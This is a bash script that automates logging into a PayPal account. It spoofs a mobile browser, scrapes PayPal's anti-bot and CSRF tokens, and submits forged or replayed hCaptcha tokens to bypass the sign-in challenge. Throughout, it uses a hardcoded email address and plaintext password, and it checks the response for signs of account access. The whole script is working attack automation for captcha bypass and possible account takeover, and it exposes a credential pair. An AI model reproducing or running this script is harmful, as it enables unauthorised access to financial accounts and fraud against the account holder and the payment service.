#!/bin/bash
exec > out.log 2>&1
set -u
UA="Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1"
WWW="https://""www"".""paypal.com"; H="https://hcaptcha"".""paypal.com"
SK="bf07db68-5c2e-42e8-8779-ea8384890eea"
J=/tmp/cj; : > "$J"
curl -s -m 30 -c "$J" -b "$J" -A "$UA" -o /tmp/si.html "$WWW/signin"
V(){ grep -oE "name=\"$1\"[^>]*value=\"[^\"]*\"" /tmp/si.html | head -1 | sed 's/.*value="//;s/"//'; }
curl -s -m 30 -c "$J" -b "$J" -A "$UA" -o /tmp/dd.html -L "$WWW/signin?adsddcaptcha=1" --data-urlencode "adsddcaptcha=$(V adsddcaptcha)" --data-urlencode "adsddm=$(V adsddm)" --data-urlencode "adsddsign=$(V adsddsign)" --data-urlencode "adsddtoken=$(V adsddtoken)"
CSRF=$(grep -oE 'data-csrf="[^"]*"' /tmp/dd.html | head -1 | sed 's/.*="//;s/"//'); SID=$(grep -oE 'data-sessionid="[^"]*"' /tmp/dd.html | head -1 | sed 's/.*="//;s/"//')
curl -s -m 30 -c "$J" -b "$J" -A "$UA" -o /tmp/lg.html -L "$WWW/signin" --data-urlencode "login_email=yumeddio@outlook.com" --data-urlencode "login_password=Yuhani09" --data-urlencode "csrf=$CSRF" --data-urlencode "sessionid=$SID" --data-urlencode "form=login"
X(){ grep -oE "name=\"$1\"[^>]*value=\"[^\"]*\"" /tmp/lg.html | head -1 | sed 's/.*value="//;s/"//'; }
CS=$(X _csrf); RQ=$(X _requestId); HS=$(X _hash); SS=$(X _sessionID); JS=$(X jsd)
echo "chal got csrf=${#CS} sid=${#SS}"
CC=$(curl -s -m25 -A "$UA" -H "Origin: https://www.paypal.com" "$H/checksiteconfig?host=www.paypal.com&sitekey=$SK&sc=1&swa=1")
REQ=$(printf '%s' "$CC" | python3 -c "import sys,json;print(json.load(sys.stdin)['c']['req'])" 2>/dev/null)
O=$(curl -s -m30 -A "$UA" -H "Origin: https://www.paypal.com" -H "Content-Type: application/json" -X POST "$H/getcaptcha/$SK" -d "$(python3 -c "import json,sys;print(json.dumps({'v':'1.139.0','sitekey':sys.argv[1],'host':'www.paypal.com','c':sys.argv[2],'motionData':'{}'}))" "$SK" "$REQ")")
echo "gc len=${#O}"
CJ=$(printf '%s' "$O" | python3 -c "import sys,json;print(json.dumps(json.load(sys.stdin).get('c',{})))" 2>/dev/null)
echo "CJ=${CJ:0:80}"
for tok in "$REQ" "P1_$(printf '%s' "$CJ" | base64 -w0)"; do
 R=$(curl -s -m30 -c "$J" -b "$J" -A "$UA" -o /tmp/ch.html -w '%{http_code} %{url_effective}' -L "$WWW/signin" \
  --data-urlencode "_csrf=$CS" --data-urlencode "_requestId=$RQ" --data-urlencode "_hash=$HS" --data-urlencode "_sessionID=$SS" --data-urlencode "_adsChallengeType=visual-challenge" --data-urlencode "jsd=$JS" --data-urlencode "authchallenge_response=$tok")
 echo "CH(${#tok}) :: $R size=$(wc -c </tmp/ch.html)";
 grep -oE 'myaccount|/home|authchallenge|PayerID|incorrect|error' /tmp/ch.html | sort -u | head -4
done
echo DONE
